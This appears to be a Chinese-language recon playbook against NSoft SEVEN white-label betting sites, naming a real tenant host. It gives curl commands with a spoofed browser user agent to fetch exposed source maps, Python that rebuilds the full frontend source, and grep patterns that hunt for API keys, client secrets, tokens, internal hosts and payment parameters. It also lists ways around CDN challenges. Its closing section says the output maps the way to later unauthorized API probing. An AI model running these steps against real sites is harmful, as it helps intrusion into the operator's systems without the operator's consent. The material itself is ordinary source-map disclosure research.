# NSoft SEVEN 白标前端 sourcemap 匿名下载 → sourcesContent 完整源码还原

## 0) 前置
- 目标为 SEVEN 白标静态站：`<tenant>.web.7platform.net`（生产）、`staging-<tenant>.web.7platform.net`（预发）。
- Netlify 托管，纯静态，零 Cookie / 零 Token / 零签名；只读 GET。
- 执行机有系统代理时优先 `--noproxy '*'`；部分 CDN 对默认 curl UA 有质询，带浏览器 UA。

## 1) 一发定性

```bash
H=mozzartserbia.web.7platform.net
curl -sS -A "Mozilla/5.0 ... Chrome/120" -o app.js.map -D h.txt -w '%{http_code} %{size_download}\n' \
  "https://$H/js/app.js.map"
head -5 h.txt
```

判据：`200` + `server: Netlify` + `content-length` 约 1.1MB + body 以 `{"version":3,"file":"app.js","sources":["app.js"],"sourcesContent":["window.SETUP = {` 开头。

## 2) 预发对照组（证明是构建管线默认行为）

```bash
curl -sS -A "Mozilla/5.0 ... Chrome/120" -o /dev/null -D - -w '%{http_code} %{size_download}\n' \
  "https://staging-<tenant>.web.7platform.net/js/app.js.map"
```

## 3) 本地解析与判据

```bash
python3 - <<'EOF'
import json
d = json.load(open('app.js.map'))
print('version', d['version'], 'sources', len(d['sources']))
sc = d.get('sourcesContent') or []
print('sourcesContent entries', len(sc), 'total chars', sum(map(len, sc)))
EOF
```

本次实测：`sources` 1 条、`sourcesContent` 1 条、合计 777427 字符（完整 app.js 构建前源码）。

## 4) 还原源码树并榨取

```bash
python3 - <<'EOF'
import json, os, re
d = json.load(open('app.js.map'))
root = 'src_out'
for name, body in zip(d['sources'], d.get('sourcesContent') or []):
    if body is None: continue
    p = os.path.join(root, re.sub(r'^\.\./|^/', '', name))
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, 'w', encoding='utf-8').write(body)
print('done')
EOF

grep -rEn 'https?://[A-Za-z0-9._-]+' src_out | sort -u | head -50     # 内部 API/CDN/支付主机
grep -rEn 'apiKey|apikey|clientSecret|token|window\.SETUP|company\.id|debug' src_out | head -50
```

重点收割：`window.SETUP`（debug 开关、版本号、company.id、环境 mode）、`*.nsoftcdn.com` / `int-*.nsoft.cloud` 一类内部主机、支付集成参数、后台路由与业务模块命名。

## 5) 阴性对照

- 主 JS（`/js/app.js`）尾部确有 `//# sourceMappingURL=app.js.map`，证明映射文件是构建产物的一部分。
- 取一个随机不存在的 `/js/zzq-<rand>.js.map` 应为 404/空，排除 catch-all 回落导致的假阳性。

## 6) 常见失败原因

| 现象 | 原因 |
|---|---|
| 404 | 构建已关 sourcemap，或文件名不是 app.js.map（先读主 JS 尾部 `sourceMappingURL=`） |
| 200 但 `sourcesContent` 为空 | 只带 mappings，仅能做位置映射，无源码 |
| 403 / JS 挑战页 | CDN UA/Referer 策略，带浏览器 UA + `Referer: https://<host>/` |
| content-length 与预期差很大 | 命中了预发/旧版本构建，换 host 或清缓存 |

## 7) 价值定位
low：不直接给凭据；但完整源码可把前端逆向成本降到零，为后续接口未授权探测、内部主机枚举、调试开关发现提供地图。